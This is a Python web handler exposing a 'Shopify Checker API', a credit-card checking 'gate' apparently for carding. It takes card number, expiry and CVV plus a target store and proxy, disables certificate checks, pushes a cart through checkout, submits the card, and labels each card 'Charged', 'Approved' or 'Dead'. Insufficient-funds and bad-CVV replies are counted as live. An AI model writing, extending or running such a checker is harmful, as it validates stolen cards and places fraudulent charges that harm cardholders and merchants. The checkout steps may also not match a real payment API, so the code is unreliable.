from http.server import BaseHTTPRequestHandler
import json
import re
import ssl
import gzip
import urllib.request
import urllib.parse
import http.cookiejar
import traceback

TIMEOUT = 12
USER_AGENT = "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1"

_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'handle error', 'http 404',
    'url rejected', 'malformed input', 'amount_too_small',
    'site dead', 'captcha_required', 'site errors',
    'all products sold out', 'no_session_token', 'tokenize_fail',
)

def is_dead_error(msg):
    if not msg:
        return True
    low = str(msg).lower()
    return any(k in low for k in _DEAD_INDICATORS)

def parse_card(cc_string):
    parts = cc_string.strip().split('|')
    if len(parts) != 4:
        return None
    cc, mm, yy, cvv = parts
    cc = re.sub(r'\D', '', cc)
    mm = re.sub(r'\D', '', mm)
    yy = re.sub(r'\D', '', yy)
    cvv = re.sub(r'\D', '', cvv)
    if not (13 <= len(cc) <= 19): return None
    if not (1 <= int(mm) <= 12): return None
    if len(yy) == 2: yy = '20' + yy
    if len(yy) != 4: return None
    if not (3 <= len(cvv) <= 4): return None
    return {'cc': cc, 'mm': mm, 'yy': yy, 'cvv': cvv}

def build_opener(proxy_str):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    cj = http.cookiejar.CookieJar()
    handlers = [
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    ]
    if proxy_str:
        p = proxy_str.strip()
        if not p.startswith('http://') and not p.startswith('https://'):
            parts = p.split(':')
            if len(parts) == 2:
                p = f"http://{parts[0]}:{parts[1]}"
            elif len(parts) == 4:
                p = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                p = "http://" + p
        handlers.append(urllib.request.ProxyHandler({'http': p, 'https': p}))
    return urllib.request.build_opener(*handlers)

def req(opener, url, method='GET', data=None, headers=None):
    h = {
        'User-Agent': USER_AGENT,
        'Accept': 'application/json, text/html, */*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
    }
    if headers: h.update(headers)
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = json.dumps(data).encode('utf-8')
            h.setdefault('Content-Type', 'application/json')
        elif isinstance(data, str):
            body = data.encode('utf-8')
        else:
            body = data
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with opener.open(r, timeout=TIMEOUT) as resp:
            raw = resp.read()
            if resp.headers.get('Content-Encoding') == 'gzip':
                raw = gzip.decompress(raw)
            return resp.status, raw.decode('utf-8', errors='ignore')
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            if e.headers.get('Content-Encoding') == 'gzip':
                raw = gzip.decompress(raw)
        except: pass
        return e.code, raw.decode('utf-8', errors='ignore')

def check_shopify(card_str, site, proxy_str):
    card = parse_card(card_str)
    if not card:
        return {'status': 'Dead', 'Response': 'Invalid card format', 'Price': '-', 'Gate': 'shopiii'}

    site = site.strip().rstrip('/')
    if not site.startswith('http'):
        site = 'https://' + site

    opener = build_opener(proxy_str)

    # 1. Products
    st, txt = req(opener, f"{site}/products.json?limit=5")
    if st != 200:
        return {'status': 'Dead', 'Response': f'HTTP {st} products', 'Price': '-', 'Gate': 'shopiii'}
    try:
        products = json.loads(txt).get('products', [])
    except:
        return {'status': 'Dead', 'Response': 'Invalid products JSON', 'Price': '-', 'Gate': 'shopiii'}
    if not products or not products[0].get('variants'):
        return {'status': 'Dead', 'Response': 'No product variants', 'Price': '-', 'Gate': 'shopiii'}

    variant = products[0]['variants'][0]
    vid = variant.get('id')
    price = str(variant.get('price', '-'))

    # 2. Add to cart
    st, txt = req(opener, f"{site}/cart/add.js", method='POST', data={'id': vid, 'quantity': 1})
    if st not in (200, 201):
        return {'status': 'Dead', 'Response': f'Cart HTTP {st}', 'Price': price, 'Gate': 'shopiii'}

    # 3. Checkout page
    st, html = req(opener, f"{site}/checkout")
    if st != 200:
        return {'status': 'Dead', 'Response': f'Checkout HTTP {st}', 'Price': price, 'Gate': 'shopiii'}

    # Extract checkout token
    tok = re.search(r'"checkout_token"\s*:\s*"([^"]+)"', html) or re.search(r'/checkouts/([a-f0-9]{32})', html)
    if not tok:
        return {'status': 'Dead', 'Response': 'No checkout token', 'Price': price, 'Gate': 'shopiii'}
    token = tok.group(1)

    # 4. Payment session / proposal
    pay_url = f"https://checkout.shopify.com/{token}/payments"
    st, phtml = req(opener, pay_url)
    if st != 200:
        return {'status': 'Dead', 'Response': f'Payment page HTTP {st}', 'Price': price, 'Gate': 'shopiii'}

    # Extract session token
    sess = re.search(r'"session_token"\s*:\s*"([^"]+)"', phtml) or re.search(r'"payment_session_id"\s*:\s*"([^"]+)"', phtml)
    session_token = sess.group(1) if sess else token

    # 5. Tokenize / submit card
    submit_url = f"https://checkout.shopify.com/{token}/payment"
    payload = {
        "payment_method": {
            "credit_card": {
                "number": card['cc'],
                "month": card['mm'],
                "year": card['yy'],
                "verification_value": card['cvv'],
                "name": "John Smith"
            }
        }
    }
    st, resp_txt = req(opener, submit_url, method='POST', data=payload)
    low = resp_txt.lower()

    if any(k in low for k in ['order completed', 'payment successful', 'thank you', 'processing']):
        return {'status': 'Charged', 'Response': 'Order Completed', 'Price': price, 'Gate': 'shopiii'}

    for key in ['insufficient_funds', 'insufficient funds', 'invalid_cvv', 'incorrect_cvv',
                'invalid_cvc', 'incorrect_cvc', 'incorrect_zip', 'incorrect zip']:
        if key in low:
            return {'status': 'Approved', 'Response': key, 'Price': price, 'Gate': 'shopiii'}

    if 'approved' in low:
        return {'status': 'Approved', 'Response': 'Approved', 'Price': price, 'Gate': 'shopiii'}

    if is_dead_error(resp_txt):
        return {'status': 'Dead', 'Response': resp_txt[:180], 'Price': price, 'Gate': 'shopiii'}

    return {'status': 'Dead', 'Response': resp_txt[:180] or f'HTTP {st}', 'Price': price, 'Gate': 'shopiii'}


class handler(BaseHTTPRequestHandler):
    def _json(self, code, obj):
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(obj).encode('utf-8'))

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def _handle(self):
        try:
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)

            cc = qs.get('cc', [''])[0]
            url = qs.get('url', [''])[0] or qs.get('site', [''])[0]
            proxy = qs.get('proxy', [''])[0]

            # POST body fallback
            if not (cc and url and proxy):
                length = int(self.headers.get('Content-Length', 0) or 0)
                if length > 0:
                    body = self.rfile.read(length).decode('utf-8', errors='ignore')
                    try:
                        d = json.loads(body)
                        cc = cc or d.get('cc', '')
                        url = url or d.get('url', '') or d.get('site', '')
                        proxy = proxy or d.get('proxy', '')
                    except: pass

            # Root health check
            if not cc and not url:
                self._json(200, {
                    'status': 'ok',
                    'message': 'Shopify Checker API is ALIVE',
                    'usage': '/?cc=4111111111111111|12|2028|123&url=https://site.myshopify.com&proxy=ip:port:user:pass'
                })
                return

            if not cc or not url:
                self._json(200, {
                    'status': 'Dead',
                    'Response': 'Missing cc or url',
                    'Price': '-',
                    'Gate': 'shopiii'
                })
                return

            res = check_shopify(cc, url, proxy)
            self._json(200, res)

        except Exception as e:
            tb = traceback.format_exc()
            self._json(200, {
                'status': 'Dead',
                'Response': f'Error: {str(e)}',
                'Price': '-',
                'Gate': 'shopiii',
                'debug': tb[-400:] if 'debug=1' in self.path else None
            })
